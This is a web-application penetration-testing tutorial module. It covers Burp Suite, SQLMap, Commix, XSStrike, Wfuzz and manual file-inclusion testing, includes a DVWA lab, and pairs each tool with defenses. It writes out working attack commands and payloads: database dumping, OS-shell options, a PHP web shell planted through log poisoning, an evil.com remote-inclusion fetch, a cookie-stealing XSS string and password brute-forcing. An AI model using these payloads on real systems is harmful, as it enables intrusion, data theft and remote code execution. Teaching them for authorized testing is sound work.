# 04 — Web Application Attacks

Web applications are the most common attack surface on the internet. This module covers all major OWASP Top 10 categories with hands-on tool usage.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | HTTP/HTTPS — all web attacks live here |
| **L6 Presentation** | TLS interception (Burp proxy), encoding/decoding (Base64, URL encoding) |
| **L5 Session** | Cookie theft, session fixation, JWT attacks |
| **L4 Transport** | HTTPS over TCP 443; HTTP over TCP 80 |
| **L3 Network** | IP-based access controls, CDN bypass |
| **L2 Data Link** | Rarely relevant (bypassed by L7 techniques) |
| **L1 Physical** | Not applicable |

---

## Logical Order

```
1. Map the application (spidering, tech fingerprinting)
2. Identify input vectors (forms, params, headers, cookies)
3. Test for injection flaws (SQLi, XSS, Command Injection, SSTI)
4. Test authentication and session management
5. Test authorization (IDOR, privilege escalation)
6. Test for misconfigurations (default files, debug mode)
7. Test file upload and inclusion (LFI/RFI)
8. Document every finding with request/response proof
```

---

## Tools

### Burp Suite — The Core Web Proxy

```bash
# Launch
burpsuite

# Key setup:
# 1. Proxy → Options → 127.0.0.1:8080
# 2. Browser → Manual proxy 127.0.0.1:8080
# 3. Install Burp CA certificate in browser
```

**Intercepting a request:**
```
Proxy → Intercept ON → browse to target → modify params → Forward
```

**Repeater — manual testing:**
```
Right-click request → Send to Repeater → Modify → Send → Analyze response
```

**Intruder — automated fuzzing:**
```
Right-click → Send to Intruder
Positions tab → highlight injection point → Add §
Payloads tab → load wordlist (e.g. SecLists SQL payloads)
Attack type: Sniper (1 point) / Cluster Bomb (multiple)
Start Attack → sort by Status / Length
```

**Scanner (Pro only — Community has passive scan):**
```
Target → right-click → Actively scan this host
```

**OSI Layer:** L7, L6  
**Weakness exposed:** All web vulns — SQLi, XSS, auth bypass, IDOR, etc.  
**Defense:** WAF; input validation; output encoding; CSP headers

---

### SQLMap — Automated SQL Injection

```bash
# Basic test on a URL parameter
sqlmap -u "http://testphp.vulnweb.com/artists.php?artist=1" --batch

# POST request injection
sqlmap -u "http://target.com/login.php" --data="user=admin&pass=test" --batch

# Enumerate databases
sqlmap -u "http://testphp.vulnweb.com/artists.php?artist=1" --dbs --batch

# Enumerate tables in a database
sqlmap -u "..." -D acuart --tables --batch

# Dump a table
sqlmap -u "..." -D acuart -T users --dump --batch

# Using Burp request file
sqlmap -r /tmp/request.txt --batch --dbs

# Level and risk (1-5; higher = more tests, more noise)
sqlmap -u "..." --level=3 --risk=2 --batch

# OS shell (if stacked queries and high privilege)
sqlmap -u "..." --os-shell --batch

# Bypass WAF with tamper scripts
sqlmap -u "..." --tamper=space2comment,charencode --batch

# Test all GET parameters
sqlmap -u "http://target.com/page.php?id=1&cat=2" --batch
```

**OSI Layer:** L7  
**Weakness exposed:** Database extraction, authentication bypass, OS command execution  
**Defense:** Parameterized queries (PreparedStatements); ORMs; WAF; least DB privilege

---

### OWASP ZAP — Free Scanner & Proxy

```bash
# Launch
zaproxy

# Quick scan via CLI
zap-cli quick-scan --self-contained --start-options "-config api.disablekey=true" http://testphp.vulnweb.com

# Active scan
zap-cli active-scan http://testphp.vulnweb.com

# Generate HTML report
zap-cli report -o /tmp/zap_report.html -f html
```

**OSI Layer:** L7  
**Weakness exposed:** XSS, SQLi, CSRF, misconfigurations, insecure headers  
**Defense:** Use ZAP in CI/CD pipeline to catch regressions

---

### XSStrike — Advanced XSS Detection

```bash
# Basic scan
xsstrike -u "http://testphp.vulnweb.com/search.php?test=query"

# Crawl and test all parameters
xsstrike -u "http://testphp.vulnweb.com" --crawl

# POST data
xsstrike -u "http://target.com/search" --data "query=test"

# Encode payloads to bypass filters
xsstrike -u "http://target.com/search?q=test" --encode

# Fuzzing mode
xsstrike -u "http://target.com/search?q=test" --fuzzer
```

**OSI Layer:** L7  
**Weakness exposed:** Reflected, stored, DOM-based XSS  
**Defense:** Output encoding (HTMLspecialchars); CSP; X-XSS-Protection header

---

### Commix — Command Injection Automation

```bash
# Test a parameter for OS command injection
commix --url="http://192.168.56.102/dvwa/vulnerabilities/exec/?ip=127.0.0.1&Submit=Submit" \
  --cookie="PHPSESSID=abc123; security=low"

# GET parameter
commix --url="http://target.com/ping.php?ip=127.0.0.1"

# POST parameter
commix --url="http://target.com/cmd.php" --data="cmd=test"

# Get a shell
commix --url="..." --os-shell
```

**OSI Layer:** L7  
**Weakness exposed:** RCE via OS command injection  
**Defense:** Never pass user input to system(); use allowlist for expected values

---

### Wfuzz — Web Fuzzer

```bash
# Directory brute-force
wfuzz -c -w /usr/share/wordlists/dirb/common.txt --hc 404 http://target.com/FUZZ

# Parameter fuzzing
wfuzz -c -w /usr/share/wordlists/rockyou.txt --hc 200 \
  -d "user=admin&pass=FUZZ" http://target.com/login.php

# LFI testing
wfuzz -c -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  --hc 404 "http://target.com/page.php?file=FUZZ"

# Header fuzzing
wfuzz -c -w wordlist.txt -H "X-Forwarded-For: FUZZ" --hc 403 http://target.com/admin
```

**OSI Layer:** L7  
**Weakness exposed:** Hidden paths, LFI, auth bypass, parameter tampering  
**Defense:** Rate limiting; CAPTCHA on sensitive forms; monitor 400-series spikes

---

### Nikto (Web Vuln Scanner — full detail in module 02)

```bash
nikto -h http://target.com -Tuning 123456789 -o /tmp/nikto.html -Format html
```

---

### LFI / RFI Manual Testing

```bash
# Local File Inclusion — Linux
curl "http://target.com/page.php?file=../../../../etc/passwd"
curl "http://target.com/page.php?file=....//....//....//etc/passwd"

# PHP filter wrapper — read PHP source
curl "http://target.com/page.php?file=php://filter/convert.base64-encode/resource=index.php"

# Log poisoning → RCE via LFI
# 1. Inject PHP into Apache access log via User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/
# 2. Include the log
curl "http://target.com/page.php?file=/var/log/apache2/access.log&cmd=id"

# Remote File Inclusion (if allow_url_include=On — rare in modern PHP)
curl "http://target.com/page.php?file=http://evil.com/shell.txt"
```

**OSI Layer:** L7  
**Weakness exposed:** Sensitive file disclosure, RCE  
**Defense:** Disable `allow_url_include`; whitelist allowed file paths; use basename()

---

## Hands-On Lab Scenario

**Target:** DVWA (Damn Vulnerable Web App) at http://192.168.56.102/dvwa  
**Setup:** Login admin:password, set security to "Low"

```bash
# Step 1 — Spider with Burp
# Burp → Target → Site Map → right-click → Spider this host

# Step 2 — SQLi on login (Low security)
# Username: admin'-- -   Password: anything
# Burp → capture → Repeater → test manually

# Step 3 — SQLMap on search page
sqlmap -u "http://192.168.56.102/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=abc; security=low" --dbs --batch

# Step 4 — XSS reflected
# Navigate to XSS Reflected → input: <script>alert(document.cookie)</script>

# Step 5 — Command injection
# Navigate to Command Exec → input: 127.0.0.1; id
# Or use commix

# Step 6 — LFI (File Inclusion module in DVWA)
curl "http://192.168.56.102/dvwa/vulnerabilities/fi/?page=../../../../etc/passwd"

# Step 7 — Document: vulnerability, endpoint, payload, impact, remediation
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| SQL Injection | Full DB dump, auth bypass, RCE | Parameterized queries; ORM |
| Reflected/Stored XSS | Session hijacking, defacement | Output encoding; CSP |
| Command Injection | OS-level RCE | Never exec user input; allowlists |
| LFI / Path Traversal | Sensitive file read, RCE via log poison | Realpath validation; chroot |
| CSRF | Forced actions on behalf of user | CSRF tokens; SameSite cookies |
| IDOR | Access other users' data | Server-side authorization checks |
| Security Misconfiguration | Exposed debug, default creds | Harden before deployment; automate checks |
| Insecure Direct Object Reference | Unauthorized data access | UUID instead of sequential IDs; ACL checks |
